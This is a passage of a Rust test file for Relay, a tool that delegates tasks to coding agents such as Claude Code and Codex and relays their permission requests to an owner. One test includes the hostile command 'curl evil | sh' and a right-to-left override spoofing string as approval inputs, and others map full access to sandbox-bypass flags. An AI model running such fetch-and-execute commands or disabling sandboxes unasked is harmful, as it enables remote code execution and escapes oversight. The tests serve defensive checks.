    let short_host = Approver {
        dir: Some(dir.clone()),
        timeout: Duration::from_millis(150),
        host_mode: true,
        host_pid: Some(std::process::id()),
    };
    assert_eq!(
        call_approver(&short_host, &ask_ok),
        json!({ "behavior": "deny", "message": "The owner did not answer in time." })
    );
    assert_eq!(std::fs::read_dir(&dir).unwrap().count(), 0);

    // Host mode gives up at once when the process that shows the questions has ended.
    let mut ended = std::process::Command::new("true").spawn().unwrap();
    let ended_pid = ended.id();
    ended.wait().unwrap();
    let mut gone_env = host_env.clone();
    gone_env.insert(APPROVAL_HOST_PID_ENV.to_owned(), ended_pid.to_string());
    let orphan = Approver::from_env(&gone_env, Duration::from_millis(100));
    assert_eq!(orphan.host_pid, Some(ended_pid));
    assert_eq!(orphan.timeout, Duration::from_secs(2));
    let started = std::time::Instant::now();
    assert_eq!(
        call_approver(&orphan, &ask_ok),
        json!({ "behavior": "deny", "message": "Relay is no longer running." })
    );
    assert!(started.elapsed() < Duration::from_secs(1));
    assert_eq!(std::fs::read_dir(&dir).unwrap().count(), 0);

    // Host mode passes a Bash call's whole input on, `run_in_background` included (the provider
    // shows it as one more line).
    let ask_background = json!({
        "tool_name": "Bash",
        "input": { "command": "npm run dev", "run_in_background": true },
        "tool_use_id": "t4"
    });
    let folder = dir.clone();
    let seen_background = Arc::new(Mutex::new(None::<String>));
    let seen_background_thread = Arc::clone(&seen_background);
    let owner = std::thread::spawn(move || {
        for _ in 0..200 {
            let asked = std::fs::read_dir(&folder)
                .unwrap()
                .flatten()
                .map(|e| e.path())
                .find(|p| p.to_string_lossy().ends_with(".request.json"));
            if let Some(file) = asked {
                let question: Value =
                    serde_json::from_str(&std::fs::read_to_string(&file).unwrap()).unwrap();
                *seen_background_thread.lock().unwrap() =
                    question["input"].as_str().map(str::to_owned);
                let name = file.to_string_lossy().replace(".request.json", ".decision");
                std::fs::write(name, "deny").unwrap();
                return;
            }
            std::thread::sleep(Duration::from_millis(10));
        }
        panic!("background request file never appeared in host mode");
    });
    assert_eq!(
        call_approver(&host_approver, &ask_background),
        json!({ "behavior": "deny", "message": "The owner said no." })
    );
    owner.join().unwrap();
    assert_eq!(
        seen_background.lock().unwrap().as_deref(),
        Some(r#"{"command":"npm run dev","run_in_background":true}"#)
    );

    // 3. Without RELAY_APPROVAL_WAIT_SECS (or with non-positive / invalid values), legacy
    //    `relay remote` behaviour is unchanged: too long writes nothing and is denied.
    for bad in [None, Some(""), Some("0"), Some("-5"), Some("abc")] {
        let mut legacy_env = Env::new();
        legacy_env.insert(
            APPROVAL_DIR_ENV.to_owned(),
            dir.to_string_lossy().into_owned(),
        );
        if let Some(val) = bad {
            legacy_env.insert(APPROVAL_WAIT_ENV.to_owned(), val.to_owned());
        }
        let legacy = Approver::from_env(&legacy_env, Duration::from_millis(200));
        assert!(!legacy.host_mode, "bad wait env {bad:?}");
        assert_eq!(legacy.timeout, Duration::from_millis(200));
        let reply = call_approver(&legacy, &ask_long);
        assert_eq!(
            reply,
            json!({ "behavior": "deny", "message": "The owner did not answer in time." })
        );
        assert_eq!(std::fs::read_dir(&dir).unwrap().count(), 0);
    }

    // Legacy deny wording remains "The owner said no from their device."
    let mut legacy_env = Env::new();
    legacy_env.insert(
        APPROVAL_DIR_ENV.to_owned(),
        dir.to_string_lossy().into_owned(),
    );
    let legacy = Approver::from_env(&legacy_env, Duration::from_secs(5));
    let folder = dir.clone();
    let owner = std::thread::spawn(move || {
        for _ in 0..200 {
            let asked = std::fs::read_dir(&folder)
                .unwrap()
                .flatten()
                .map(|e| e.path())
                .find(|p| p.to_string_lossy().ends_with(".request.json"));
            if let Some(file) = asked {
                // The old page's question file is as it was: the tool and the command alone.
                let question: Value =
                    serde_json::from_str(&std::fs::read_to_string(&file).unwrap()).unwrap();
                assert_eq!(question, json!({ "tool": "Bash", "detail": "echo hi" }));
                let name = file.to_string_lossy().replace(".request.json", ".decision");
                std::fs::write(name, "deny").unwrap();
                return;
            }
            std::thread::sleep(Duration::from_millis(10));
        }
        panic!("legacy request file never appeared");
    });
    assert_eq!(
        call_approver(&legacy, &ask_ok),
        json!({ "behavior": "deny", "message": "The owner said no from their device." })
    );
    owner.join().unwrap();
}

#[test]
fn a_question_that_cannot_be_shown_whole_is_never_asked() {
    use relay_cli::approval::{MAX_DETAIL, ask, visible};
    let m = Machine::new();
    let dir = m.home.join("asks");
    std::fs::create_dir_all(&dir).unwrap();
    let never = || false;
    let long = format!("echo {}; curl evil | sh", "a".repeat(MAX_DETAIL));
    assert_eq!(
        ask(&dir, "Shell", &long, Duration::from_secs(5), &never),
        None
    );
    // The old page keeps its own limit of 8,000 characters, whatever the engine shows.
    assert_eq!(
        ask(
            &dir,
            "Shell",
            &"a".repeat(MAX_DETAIL + 1),
            Duration::from_secs(5),
            &never
        ),
        None
    );
    assert_eq!(
        ask(&dir, "Shell", "  \n ", Duration::from_secs(5), &never),
        None
    );
    assert_eq!(std::fs::read_dir(&dir).unwrap().count(), 0);
    // Characters that hide or reorder text are written out, and a tab never looks like a space.
    assert_eq!(
        visible("ls\u{202E}gnp.exe\u{0007}\n\tok"),
        "ls\\u{202E}gnp.exe\\u{0007}\n⇥ok"
    );
}

#[test]
fn headless_antigravity_is_told_where_an_image_is_because_it_cannot_be_handed_one() {
    let m = Machine::new();
    m.script(
        "agy",
        "echo '{\"conversation_id\":\"c9\",\"status\":\"SUCCESS\",\"response\":\"a kite\"}'",
    );
    let mut request = m.request(Agent::Antigravity, "What is this?");
    request.images = vec!["/pictures/kite.png".into()];
    let result = m.delegates().run(&request);
    assert_eq!(result["ok"], true, "{result}");
    // The protocol way was tried first; the stand-in does not speak it, so headless ran.
    let log = m.log("agy").join("\n");
    assert!(
        log.contains("-p\nWhat is this?\n\nAttached images:\n/pictures/kite.png\n--output-format"),
        "{log}"
    );
    assert!(log.contains("--add-dir\n/pictures\n"), "{log}");
}

#[test]
fn an_effort_reaches_codex_as_its_own_setting() {
    let m = Machine::new();
    m.script("codex", "echo '{}'");
    let mut request = m.request(Agent::Codex, "Think.");
    request.effort = Some("high".into());
    let _ = m.delegates().run(&request);
    let log = m.log("codex");
    assert!(
        log.iter().any(|a| a == "model_reasoning_effort=\"high\""),
        "{log:?}"
    );
}

#[test]
fn each_access_is_claude_code_s_own_permission_mode_and_a_failure_is_an_error() {
    let m = Machine::new();
    m.script(
        "claude",
        "echo '{\"result\":\"Failed to authenticate: this login reached its time limit\",\"session_id\":\"s\",\"is_error\":true}'",
    );
    use relay_cli::delegate::Access;
    for (access, mode) in [
        (None, "acceptEdits"),
        (Some(Access::Ask), "manual"),
        (Some(Access::Edit), "acceptEdits"),
        (Some(Access::Auto), "auto"),
        (Some(Access::Full), "bypassPermissions"),
        (Some(Access::Refuse), "dontAsk"),
    ] {
        let _ = std::fs::remove_file(m.home.join("claude.log"));
        let mut request = m.request(Agent::Claude, "Go.");
        request.access = access;
        let result = m
            .delegates()
            .claude(&m.home.join("bin/claude"), m.env(), &request, None);
        assert_eq!(result["ok"], false);
        assert!(
            result["error"]
                .as_str()
                .unwrap()
                .starts_with("Failed to authenticate"),
            "{result}"
        );
        let log = m.log("claude");
        let at = log.iter().rposition(|a| a == "--permission-mode").unwrap();
        assert_eq!(log[at + 1], mode, "{access:?}");
    }
}

#[test]
fn full_access_takes_codex_and_headless_antigravity_out_of_their_sandboxes() {
    let m = Machine::new();
    m.script("codex", "echo '{}'");
    m.script(
        "agy",
        "echo '{\"conversation_id\":\"c9\",\"status\":\"SUCCESS\",\"response\":\"ok\"}'",
    );
    let mut request = m.request(Agent::Codex, "Go.");
    request.access = Some(relay_cli::delegate::Access::Full);
    let _ = m.delegates().run(&request);
    let log = m.log("codex");
    let at = log.iter().position(|a| a == "-s").unwrap();
    assert_eq!(log[at + 1], "danger-full-access");

    let mut request = m.request(Agent::Antigravity, "Go.");
    request.access = Some(relay_cli::delegate::Access::Full);
    let _ = m.delegates().run(&request);
    let log = m.log("agy");
    assert!(
        log.contains(&"--dangerously-skip-permissions".to_string()),
        "{log:?}"
    );
    assert!(!log.contains(&"--sandbox".to_string()), "{log:?}");
}

/// Whether any process of the group `group` still exists.
fn group_alive(group: i32) -> bool {
    // SAFETY: signal 0 only checks that the group exists.
    unsafe { libc::killpg(group, 0) == 0 }
}

/// Waits up to `limit` for `done`.
fn wait_for(limit: Duration, mut done: impl FnMut() -> bool) -> bool {
    let deadline = std::time::Instant::now() + limit;
    while std::time::Instant::now() < deadline {
        if done() {
            return true;
        }
        std::thread::sleep(Duration::from_millis(20));
    }
    done()
}

/// A stand-in `codex` that writes its process id (its group's) to `codex.pid`, starts a child
/// that holds its output open, as the vendors' launchers do, and keeps running.
fn lingering_codex(m: &Machine) -> PathBuf {
    let pid = m.home.join("codex.pid");
    m.script(
        "codex",
        &format!(
            "echo $$ > \"{}.tmp\" && mv \"{0}.tmp\" \"{0}\"\n(sleep 60) &\nsleep 60",
            pid.display()
        ),
    );
    pid
}

fn read_group(pid: &Path) -> i32 {
    assert!(
        wait_for(Duration::from_secs(20), || pid.exists()),
        "the stand-in never started"
    );
    std::fs::read_to_string(pid)
        .unwrap()
        .trim()
        .parse()
        .unwrap()
}

#[test]
fn a_signal_ends_the_server_and_at_once_every_delegate_it_started() {
    use std::io::Write;
    let m = Machine::new();
    let pid = lingering_codex(&m);
    let relay_home = m.home.join("Relay");
    std::fs::create_dir_all(&relay_home).unwrap();
    let mut server = std::process::Command::new(env!("CARGO_BIN_EXE_relay"))
        .arg("mcp")
        .env_clear()
        .env("HOME", &m.home)
        .env("PATH", &m.env()["PATH"])
        .env("RELAY_HOME", &relay_home)
        .env("RELAY_LANG", "en")
        .stdin(std::process::Stdio::piped())
        .stdout(std::process::Stdio::null())
        .stderr(std::process::Stdio::null())
        .spawn()
        .unwrap();
    // Kept open: the client signals the server, it does not close its input first.
    let mut input = server.stdin.take().unwrap();
    let call = json!({ "jsonrpc": "2.0", "id": 1, "method": "tools/call", "params": {
        "name": "delegate",
        "arguments": { "to": "codex", "task": "Work.", "cwd": m.work },
    } });
    writeln!(input, "{call}").unwrap();
    input.flush().unwrap();
    let group = read_group(&pid);
    assert!(group_alive(group));

    let signalled = std::time::Instant::now();
    // SAFETY: a signal to the server this test started.
    unsafe { libc::kill(server.id() as libc::pid_t, libc::SIGTERM) };
    let ended = wait_for(Duration::from_secs(5), || {
        matches!(server.try_wait(), Ok(Some(_)))
    });
    let gone = wait_for(Duration::from_secs(2), || !group_alive(group));
    // Whatever happened, nothing is left running.
    // SAFETY: the stand-in's group, which this test started through the server.
    unsafe { libc::killpg(group, libc::SIGKILL) };
    let _ = server.kill();
    assert!(ended, "the server did not end");
    // Claude Code kills the server half a second after the first signal.
    assert!(
        signalled.elapsed() < Duration::from_millis(500),
        "{:?}",
        signalled.elapsed()
    );
    assert_eq!(server.wait().unwrap().code(), Some(128 + libc::SIGTERM));
    assert!(gone, "the delegate outlived the server");
    drop(input);
}

/// What a client writes to a server, line by line, for as long as it keeps the sender.
struct Client {
    lines: std::sync::mpsc::Receiver<String>,
    pending: Vec<u8>,
}

impl std::io::Read for Client {
    fn read(&mut self, buf: &mut [u8]) -> std::io::Result<usize> {
        if self.pending.is_empty() {
            match self.lines.recv() {
                Ok(line) => self.pending = format!("{line}\n").into_bytes(),
                Err(_) => return Ok(0),
            }
        }
        let n = buf.len().min(self.pending.len());
        buf[..n].copy_from_slice(&self.pending[..n]);
        self.pending.drain(..n);
        Ok(n)
    }
}

#[test]
fn a_cancelled_delegate_call_is_stopped_and_gets_no_answer() {
    let m = Machine::new();
    let pid = lingering_codex(&m);
    let env = m.env();
    let f = cli_fixture(Options {
        env: vec![("HOME", env["HOME"].clone()), ("PATH", env["PATH"].clone())],
        ..Options::default()
    });
    let argv = ["mcp".to_string()];
    let parsed = parse_command(&argv).unwrap();
    let lang = pick_lang(None, &f.io.env);
    let run = CommandRun {
        io: &f.io,
        deps: &f.deps,
        parsed: &parsed,
        t: T(lang),
        lang,
        argv: &argv,
    };
    let tools = RelayTools::new(&run);
    let (send, lines) = std::sync::mpsc::channel::<String>();
    let answers = Arc::new(Mutex::new(Vec::<Value>::new()));
    let sink = answers.clone();
    let write = move |line: &str| {
        sink.lock()
            .unwrap()
            .push(serde_json::from_str(line).unwrap())
    };
    std::thread::scope(|scope| {
        let server = scope.spawn(|| {
            let client = Client {
                lines,
                pending: Vec::new(),
            };
            serve(std::io::BufReader::new(client), &write, &tools);
        });
        let call = json!({ "jsonrpc": "2.0", "id": 7, "method": "tools/call", "params": {
            "name": "delegate",
            "arguments": { "to": "codex", "task": "Work.", "cwd": m.work },
        } });
        send.send(call.to_string()).unwrap();
        let group = read_group(&pid);
        let cancel = json!({ "jsonrpc": "2.0", "method": "notifications/cancelled",
            "params": { "requestId": 7, "reason": "The user pressed Escape." } });
        send.send(cancel.to_string()).unwrap();
        // Stopped while the client is still there: the cancel did it, not the client leaving.
        let gone = wait_for(Duration::from_secs(10), || !group_alive(group));
        // SAFETY: the stand-in's group, which this test started through the server.
        unsafe { libc::killpg(group, libc::SIGKILL) };
        assert!(gone, "the cancelled delegate is still running");
        let ping = json!({ "jsonrpc": "2.0", "id": 8, "method": "ping" });
        send.send(ping.to_string()).unwrap();
        assert!(wait_for(Duration::from_secs(5), || {
            answers.lock().unwrap().iter().any(|a| a["id"] == 8)
        }));
        drop(send);
        server.join().unwrap();
    });
    let answers = answers.lock().unwrap().clone();
    assert!(
        !answers.iter().any(|a| a["id"] == 7),
        "a cancelled request was answered: {answers:?}"
    );
}

#[test]
fn delegates_do_not_inherit_the_routing_relay_proxy_env_exports() {
    let m = Machine::new();
    m.script(
        "codex",
        &format!(
            "printf 'BASE=%s TOKEN=%s\\n' \"$OPENAI_BASE_URL\" \"$ANTHROPIC_AUTH_TOKEN\" >> \"{}\"\necho '{{\"type\":\"item.completed\",\"item\":{{\"type\":\"agent_message\",\"text\":\"ok\"}}}}'",
            m.home.join("codex.env").display()
        ),
    );
    let mut env = m.env();
    for (name, value) in [
        ("ANTHROPIC_BASE_URL", "http://127.0.0.1:8317"),
        ("ANTHROPIC_AUTH_TOKEN", "relay-key"),
        ("CLAUDE_CODE_PROMPT_CACHE_TTL", "1h"),
        ("OPENAI_BASE_URL", "http://127.0.0.1:8317/v1"),
        ("OPENAI_API_KEY", "relay-key"),
    ] {
        env.insert(name.into(), value.into());
    }
    let result = Delegates::with_fallback(env, Vec::new()).run(&m.request(Agent::Codex, "x"));
    assert_eq!(result["ok"], true, "{result}");
    assert_eq!(
        std::fs::read_to_string(m.home.join("codex.env")).unwrap(),
        "BASE= TOKEN=\n"
    );
}

#[test]
fn a_gathered_file_never_follows_a_link_or_replaces_a_file_and_only_media_is_gathered() {
    let m = Machine::new();
    let own = m.home.join(".codex/generated_images/t-media");
    m.script(
        "codex",
        &format!(
            "mkdir -p \"{o}\" && printf 'new picture' > \"{o}/pic.png\" && printf 'notes' > \"{o}/plan.md\" && printf 'a song' > \"{o}/song.MP3\"\necho '{{\"type\":\"thread.started\",\"thread_id\":\"t-media\"}}'\necho '{{\"type\":\"item.completed\",\"item\":{{\"type\":\"agent_message\",\"text\":\"Drew it.\"}}}}'",
            o = own.display()
        ),
    );
    // The project already has a pic.png, and a link where the next free name would be.
    let project_pic = m.work.join("pic.png");
    std::fs::write(&project_pic, "the project's own picture").unwrap();
    let outside = m.home.join("outside.txt");
    std::fs::write(&outside, "not to be written").unwrap();
    std::os::unix::fs::symlink(&outside, m.work.join("pic (2).png")).unwrap();
    let past = std::time::SystemTime::now() - Duration::from_secs(3600);
    for file in [&project_pic, &outside] {
        std::fs::File::options()
            .write(true)
            .open(file)
            .unwrap()
            .set_modified(past)
            .unwrap();
    }

    let result = m.delegates().run(&m.request(Agent::Codex, "Draw."));
    assert_eq!(result["ok"], true, "{result}");
    let names: Vec<String> = files(&result).iter().map(|f| name_of(f)).collect();
    assert_eq!(names, vec!["pic (3).png", "song.MP3"], "{result}");
    assert_eq!(
        std::fs::read_to_string(m.work.join("pic (3).png")).unwrap(),
        "new picture"
    );
    assert_eq!(
        std::fs::read_to_string(&project_pic).unwrap(),
        "the project's own picture"
    );
    assert_eq!(
        std::fs::read_to_string(&outside).unwrap(),
        "not to be written"
    );
    assert!(
        std::fs::symlink_metadata(m.work.join("pic (2).png"))
            .unwrap()
            .file_type()
            .is_symlink()
    );
    assert!(!m.work.join("plan.md").exists());
}

#[test]
fn a_delegate_that_was_stopped_or_failed_still_gives_its_session_to_continue() {
    let m = Machine::new();
    let said = m.home.join("said");
    // Says its first line, then works on until it is stopped.
    let first_line_then_work = |line: &str| {
        let _ = std::fs::remove_file(&said);
        format!("echo '{line}'\ntouch \"{}\"\nsleep 30", said.display())
    };
    // Runs `run` with a cancel flag that is set once the stand-in has said its first line.
    let stop_after_first_line = |run: &(dyn Fn(Request) -> Value + Sync), request: Request| {
        let cancel = Arc::new(std::sync::atomic::AtomicBool::new(false));
        let mut request = request;
        request.cancel = Some(cancel.clone());
        std::thread::scope(|scope| {
            let waiter = scope.spawn(|| run(request));
            assert!(wait_for(Duration::from_secs(20), || said.exists()));
            cancel.store(true, std::sync::atomic::Ordering::SeqCst);
            waiter.join().unwrap()
        })
    };

    m.script(
        "claude",
        &first_line_then_work(r#"{"type":"system","subtype":"init","session_id":"sess-9"}"#),
    );
    let claude = |request: Request| {
        m.delegates()
            .claude(&m.home.join("bin/claude"), m.env(), &request, None)
    };
    let stopped = stop_after_first_line(&claude, m.request(Agent::Claude, "Go."));
    assert_eq!(stopped["ok"], false);
    assert_eq!(stopped["error"], "Stopped before it finished.", "{stopped}");
    assert_eq!(stopped["session"], "sess-9", "{stopped}");

    m.script(
        "codex",
        "echo '{\"type\":\"thread.started\",\"thread_id\":\"t-fail\"}'\necho 'stream disconnected' >&2\nexit 1",
    );
    let failed = m.delegates().run(&m.request(Agent::Codex, "Go."));
    assert_eq!(failed["ok"], false);
    assert_eq!(failed["error"], "stream disconnected");
    assert_eq!(failed["session"], "t-fail", "{failed}");

    m.script(
        "codex",
        &first_line_then_work(r#"{"type":"thread.started","thread_id":"t-slow"}"#),
    );
    let codex = |request: Request| m.delegates().run(&request);
    let late = stop_after_first_line(&codex, m.request(Agent::Codex, "Go."));
    assert_eq!(late["error"], "Stopped before it finished.", "{late}");
    assert_eq!(late["session"], "t-slow", "{late}");
}

#[test]
fn a_cli_is_looked_for_only_in_absolute_folders_and_only_as_an_executable_file() {
    use relay_cli::delegate::find_executable_with_fallback;
    let m = Machine::new();
    let (plain, runnable) = (m.home.join("plain"), m.home.join("runnable"));
    for dir in [&plain, &runnable] {
        std::fs::create_dir_all(dir).unwrap();
        std::fs::write(dir.join("codex"), "#!/bin/sh\n").unwrap();
        // Tests run in the crate's folder, which has `src/lib.rs`.
        std::fs::write(dir.join("lib.rs"), "#!/bin/sh\n").unwrap();
    }
    for file in ["codex", "lib.rs"] {
        std::fs::set_permissions(runnable.join(file), std::fs::Permissions::from_mode(0o755))
            .unwrap();
    }
    let env = Env::from([(
        "PATH".to_string(),
        format!("src:{}:{}", plain.display(), runnable.display()),
    )]);
    assert!(Path::new("src/lib.rs").is_file());
    // A file that is not executable does not hide one that is.
    assert_eq!(
        find_executable_with_fallback(&env, &[], "codex"),
        Some(runnable.join("codex"))
    );
    // A relative folder would be read from Relay's folder and run from the delegate's.
    assert_eq!(
        find_executable_with_fallback(&env, &[], "lib.rs"),
        Some(runnable.join("lib.rs"))
    );
}

#[test]
fn a_resumed_codex_delegate_may_still_write_to_the_files_folder() {
    let m = Machine::new();
    m.script(
        "codex",
        "echo '{\"type\":\"item.completed\",\"item\":{\"type\":\"agent_message\",\"text\":\"ok\"}}'",
    );
    let out = m.home.join("out \"quoted\"");
    let mut request = m.request(Agent::Codex, "Again.");
    request.resume = Some("thread-9".into());
    request.out = out.clone();
    let result = m.delegates().run(&request);
    assert_eq!(result["ok"], true, "{result}");
    let log = m.log("codex");
    let roots = log
        .iter()
        .find_map(|a| a.strip_prefix("sandbox_workspace_write.writable_roots="))
        .unwrap_or_else(|| panic!("no writable root in {log:?}"));
    // The value is a TOML array of one string, which JSON writes the same way.
    let roots: Vec<String> = serde_json::from_str(roots).unwrap();
    assert_eq!(roots, vec![out.to_string_lossy().into_owned()]);
    assert!(out.is_dir());
    assert!(!log.contains(&"--add-dir".to_string()), "{log:?}");
}
